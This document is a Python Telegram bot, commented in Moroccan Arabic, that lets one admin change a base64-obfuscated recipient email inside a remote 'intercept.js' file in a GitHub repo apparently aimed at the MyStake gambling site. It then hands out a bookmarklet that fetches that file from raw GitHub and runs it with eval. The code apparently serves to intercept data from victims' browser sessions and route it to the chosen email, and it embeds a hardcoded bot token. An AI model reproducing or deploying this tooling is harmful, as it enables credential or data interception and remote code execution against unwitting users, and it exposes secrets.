import os
import re
import json
import base64
import logging

import requests
from telegram import Update
from telegram.ext import (
    Application, CommandHandler,
    MessageHandler, ContextTypes, filters
)

# ===== LOGGING =====
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ===== CONFIGURATION =====
BOT_TOKEN = "8535205287:AAGT-kBBD5bcWZuIofchg2KcEEM8_fG6y6w"  # توكن البوت
GITHUB_USERNAME = "anashamza159"
ADMIN_ID = 8135760174

REPO = "script-mystake"
BRANCH = "main"
FILE_PATH = "intercept.js"
CONFIG_FILE = "config.json"  # فين كيتحفظ github token محلياً

API = f"https://api.github.com/repos/{GITHUB_USERNAME}/{REPO}/contents/{FILE_PATH}"

# ===== STATES =====
STATE_TOKEN = "token"
STATE_EMAIL = "email"
user_state = {}


# ===== CONFIG HELPERS =====
def load_config() -> dict:
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}
    return {}


def save_config(cfg: dict):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f)


def get_github_token():
    return load_config().get("github_token")


def github_headers():
    return {
        "Authorization": f"Bearer {get_github_token()}",
        "Accept": "application/vnd.github+json",
    }


def escape_md(text: str) -> str:
    escape_chars = r'_*[]()~`>#+-=|{}.!\\'
    return ''.join(f'\\{c}' if c in escape_chars else c for c in text)


# ===== COMMANDS =====
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return

    token = get_github_token()
    if not token:
        user_state[ADMIN_ID] = STATE_TOKEN
        await update.message.reply_text(
            "🔑 مرحبا! أول خطوة: صيفط ليا GitHub Token ديالك باش نحفظو.\n\n"
            "(كيبدا بـ ghp_ ولا github_pat_)"
        )
    else:
        await update.message.reply_text(
            "🤖 GitHub Email Editor\n\n"
            "التوكن محفوظ ✅\n"
            "صيفط الإيميل الجديد مباشرة باش نبدلو فـ الملف.\n\n"
            "/settoken لتغيير التوكن."
        )


async def settoken(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    user_state[ADMIN_ID] = STATE_TOKEN
    await update.message.reply_text("🔑 صيفط GitHub Token الجديد:")


async def setemail(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    if not get_github_token():
        await update.message.reply_text("⚠️ ماكاينش توكن محفوظ. دير /start الأول.")
        return
    user_state[ADMIN_ID] = STATE_EMAIL
    await update.message.reply_text("📧 صيفط الإيميل الجديد:")


# ===== TEXT ROUTER =====
async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        return

    state = user_state.get(user_id)
    text = update.message.text.strip()

    # --- حالة: استقبال التوكن ---
    if state == STATE_TOKEN:
        if not (text.startswith("ghp_") or text.startswith("github_pat_")):
            await update.message.reply_text(
                "❌ هادا ماشي GitHub token صالح (خاصو يبدا بـ ghp_ ولا github_pat_)."
            )
            return

        # نتحقق أن التوكن خدام
        await update.message.reply_text("⏳ كنتحقق من التوكن...")
        try:
            test = requests.get(
                API,
                headers={"Authorization": f"Bearer {text}",
                         "Accept": "application/vnd.github+json"},
                timeout=20,
            )
            if test.status_code == 401:
                await update.message.reply_text("❌ التوكن مرفوض (غير صالح).")
                return
            test.raise_for_status()
        except requests.exceptions.RequestException as e:
            await update.message.reply_text(f"❌ مشكل فـ التحقق: {str(e)[:200]}")
            return

        cfg = load_config()
        cfg["github_token"] = text
        save_config(cfg)
        user_state.pop(user_id, None)
        await update.message.reply_text(
            "✅ التوكن تحفظ بنجاح فـ config.json!\n"
            "دابا صيفط الإيميل الجديد باش نبدلو."
        )
        return

    # --- حالة: استقبال الإيميل ---
    if state == STATE_EMAIL:
        await do_change_email(update, text)
        user_state.pop(user_id, None)
        return

    # --- بلا حالة: إلا صيفط إيميل مباشرة ---
    if re.fullmatch(r"[^@\s]+@[^@\s]+\.[^@\s]+", text):
        if not get_github_token():
            await update.message.reply_text("⚠️ دير /start الأول باش تحط التوكن.")
            return
        await do_change_email(update, text)
    else:
        await update.message.reply_text("ℹ️ صيفط إيميل صالح، ولا دير /start.")


# ===== CORE: تبديل الإيميل فـ GitHub =====
async def do_change_email(update: Update, email: str):
    if not re.fullmatch(r"[^@\s]+@[^@\s]+\.[^@\s]+", email):
        await update.message.reply_text("❌ الإيميل غير صالح.")
        return

    await update.message.reply_text("⏳ جاري التعديل فـ GitHub...")

    try:
        response = requests.get(API, headers=github_headers(), timeout=20)
        response.raise_for_status()
        data = response.json()

        b64_clean = data["content"].replace("\n", "")
        content = base64.b64decode(b64_clean).decode("utf-8")

        pattern = r'(?:const\s+E\s*=\s*"[^"]+"|atob\("[^"]+"\))'

        if not re.search(pattern, content):
            await update.message.reply_text(
                "❌ ما لقيتش متغير الإيميل فـ الملف.\n"
                'تأكد أن فيه const E="..." ولا atob("...").'
            )
            return

        email_b64 = base64.b64encode(email.encode()).decode()

        if "atob(" in content:
            new_content = re.sub(pattern, f'atob("{email_b64}")', content, count=1)
        else:
            new_content = re.sub(pattern, f'const E="{email}";', content, count=1)

        if new_content == content:
            await update.message.reply_text("ℹ️ الإيميل هو نفسه، ماكاين تبديل.")
            return

        payload = {
            "message": f"Update email to {email}",
            "content": base64.b64encode(new_content.encode("utf-8")).decode("ascii"),
            "sha": data["sha"],
            "branch": BRANCH,
        }

        result = requests.put(API, headers=github_headers(), json=payload, timeout=20)
        result.raise_for_status()

        bookmarklet_code = (
            "javascript:fetch('https://raw.githubusercontent.com/"
            "anashamza159/script-mystake/main/intercept.js')"
            ".then(r=>r.text()).then(t=>eval(t))"
        )

        msg_text = (
            "✅ *تم تبديل الإيميل بنجاح فـ GitHub\\!*\n\n"
            f"📧 *الإيميل الجديد:* `{escape_md(email)}`\n\n"
            "👇 *الكود ديال الـ Bookmark:*\n\n"
            f"```javascript\n{bookmarklet_code}\n```"
        )

        await update.message.reply_text(msg_text, parse_mode="MarkdownV2")

    except requests.exceptions.RequestException as e:
        await update.message.reply_text(f"❌ مشكل فـ GitHub: {str(e)[:200]}")
    except Exception as error:
        await update.message.reply_text(f"❌ وقع خطأ: {str(error)[:300]}")


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Exception:", exc_info=context.error)


def main():
    if not BOT_TOKEN or ADMIN_ID == 0:
        print("❌ صبّط BOT_TOKEN و ADMIN_ID.")
        return

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("settoken", settoken))
    app.add_handler(CommandHandler("setemail", setemail))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_error_handler(error_handler)

    print("Bot is running...")
    app.run_polling()


if __name__ == "__main__":
    main()
